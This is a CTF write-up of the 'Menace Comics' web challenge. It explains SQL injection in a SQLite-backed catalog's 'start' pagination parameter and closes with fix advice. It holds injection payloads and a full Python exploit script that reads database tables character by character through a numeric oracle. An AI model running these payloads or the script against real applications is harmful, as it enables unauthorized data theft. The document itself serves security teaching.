---
title: "Hack The Holidays CTF 2026: Menace Comics (Web, SQL Injection)"
description: "A pagination parameter that returns the result of any SQLite subquery."
date: 2026-12-28 20:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, sqli, sql-injection, sqlite]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / SQL injection (SQLite numeric oracle) |
| **Difficulty** | Easy (250 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{3d8388ee4956099b7adc7ef29ca7ef9c}` |
| **Solved By** | **0xR3v3ng3r** |

---

### SQL injection through a numeric oracle in the catalog

**Overview.** Menace Comics is an online comics catalog. The home page lists items with an identifier like `MNC-<number>` and accepts a pagination parameter `?start=<N>`. As soon as a numeric parameter is injected into a database query, we think SQL injection, here against a SQLite backend.

**Reconnaissance.** Playing with `start`, we see it controls which item appears first (a kind of OFFSET). Passing not a number but an expression, we observe the server evaluates it:

![The numeric oracle via start](/assets/img/posts/hack-the-holidays-2026/menace-comics/fig1_oracle.png){: .shadow .rounded-10 }

```
?start=1       -> first item: MNC-2
?start=1+1     -> first item: MNC-3      (so 1+1 was computed = 2)
?start=(SELECT 3) -> MNC-4
```

In other words, the value rendered in `MNC-<n>` depends on the SQL result of our expression: `n = <expr> + 1`. This is a numeric oracle: the server returns, in clear, the result of any scalar subquery. It is a SQL injection (SQLite), exploitable by direct extraction (almost in-band).

**The vulnerability: `start` injected without parameterization.** The `start` parameter is concatenated into the query (something like `... LIMIT 1 OFFSET <start>` or `... WHERE id > <start>`), with no prepared statement. So we can put a subquery there and read its result through the displayed identifier. Since SQLite exposes `sqlite_master`, we first map the database:

```sql
?start=(SELECT count(*) FROM sqlite_master WHERE type='table')
?start=(SELECT ... name ... FROM sqlite_master ... LIMIT 1 OFFSET i)
```

We find a `staff_notes` table (internal notes) with a `note` column. That is the target.

**Exploitation: character-by-character extraction.** The oracle returns only a number. To read a string (the `note` content), we convert it into numbers with SQLite functions: `length(expr)` for the string length, `unicode(substr(expr, pos, 1))` for the character code at position `pos`. We rebuild the note character by character:

```sql
?start=(length((SELECT note FROM staff_notes LIMIT 1)))
?start=(unicode(substr((SELECT note FROM staff_notes LIMIT 1), POS, 1)))
```

Parallelizing the positions makes extraction fast. The internal note contains the flag.

![Flag extraction from staff_notes](/assets/img/posts/hack-the-holidays-2026/menace-comics/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{3d8388ee4956099b7adc7ef29ca7ef9c}`

### Final exploit (A to Z)

`exploit.py` uses the `MNC-<n>` oracle as a read primitive: it confirms the injection (`1+1`), counts the `staff_notes` rows, then exfiltrates the `note` column character by character (via `length`/`unicode`/`substr`) and extracts the flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Menace Comics" (Hack The Holiday's 2026, EASY, 250 pts)
--------------------------------------------------------------------------------
Catalogue de BD. Le parametre ?start=<N> est injecte dans une requete SQLite
(utilise comme OFFSET / valeur numerique). Il n'est pas parametre : on peut y
mettre une EXPRESSION SQL. Le premier article affiche renvoie un identifiant
"MNC-<n>" ou n depend de la valeur de start -> ORACLE NUMERIQUE : le serveur
nous renvoie le resultat d'une sous-requete. On exfiltre ainsi, chiffre par
chiffre, le contenu de la table staff_notes (colonne note) = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, time, requests
from concurrent.futures import ThreadPoolExecutor

BASE = (sys.argv[1].rstrip("/") + "/") if len(sys.argv) > 1 else "http://localhost/"
S = requests.Session(); S.headers["User-Agent"] = "Mozilla/5.0"

def direct(expr):
    """Renvoie la valeur numerique de `expr` evaluee cote SQLite (via l'oracle MNC-<n>)."""
    for _ in range(3):
        try:
            r = S.get(BASE, params={"start": expr}, timeout=30)
            m = re.search(r"MNC-(\d+)", r.text)
            if m:
                return int(m.group(1)) - 1
        except Exception:
            time.sleep(0.4)
    return None

def get_len(expr):
    return direct(f"(length({expr}))")

def get_str(expr):
    n = get_len(expr)
    if not n:
        return ""
    chars = [None] * n
    def one(pos):
        return pos, direct(f"(unicode(substr(({expr}),{pos},1)))")
    with ThreadPoolExecutor(max_workers=8) as ex:
        for pos, code in ex.map(one, range(1, n + 1)):
            chars[pos - 1] = chr(code) if code else "?"
    return "".join(chars)

def main():
    # 1) confirmer l'injection : start=1+1 doit decaler le catalogue
    print("[*] oracle 1+1 =>", direct("(1+1)"))
    # 2) exfiltrer les notes internes (la table a ete trouvee par enumeration
    #    de sqlite_master : table 'staff_notes', colonne 'note')
    n = direct("(SELECT count(*) FROM staff_notes)")
    print("[*] staff_notes :", n, "ligne(s)")
    for i in range(n or 0):
        note = get_str(f"(SELECT note FROM staff_notes ORDER BY id LIMIT 1 OFFSET {i})")
        print(f"[*] note[{i}] = {note!r}")
        m = re.search(r"WEBVERSE\{[^}]+\}", note or "")
        if m:
            print("\n[+] FLAG :", m.group(0)); return

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The catalog's `start` parameter is injected without parameterization into a SQLite query, and the value rendered in the `MNC-<n>` identifier reflects the result of the supplied expression: we therefore have an oracle returning the result of any scalar subquery. We map the database via `sqlite_master`, spot the `staff_notes` table, then exfiltrate its `note` column character by character using `length()`, `substr()` and `unicode()`. The internal note contains the flag.

**The logic behind the challenge.** This is a SQL injection (CWE-89), the king of web vulnerabilities. The interesting point is the exfiltration channel: there is no error message or direct text output, but a numeric identifier computed from our input. That is enough to build an oracle: anything that can be reduced to a number (length, a character code, a boolean comparison) can be read. The challenge shows an injection need not return data "in clear" to be catastrophic: a simple numeric reflection turns the database into an open book. Storing a secret in a table (`staff_notes`) reachable by the same connection worsens the impact.

**How to fix it.** The fix is the absolute standard: prepared / parameterized queries (bound placeholders) for every user input, including "numeric" parameters like `start`, plus type validation (force `start` to be a bounded positive integer) and rejection of any non-conforming value. Never concatenate input into a SQL query. As defense in depth: limit the database account's rights (read-only on only the needed tables, no access to internal tables like `staff_notes` from the catalog context), do not expose values computed from untrusted input, and do not store secrets in clear in front-queryable tables. A WAF can help but does not replace parameterization.

---

*Challenge solved by **0xR3v3ng3r***
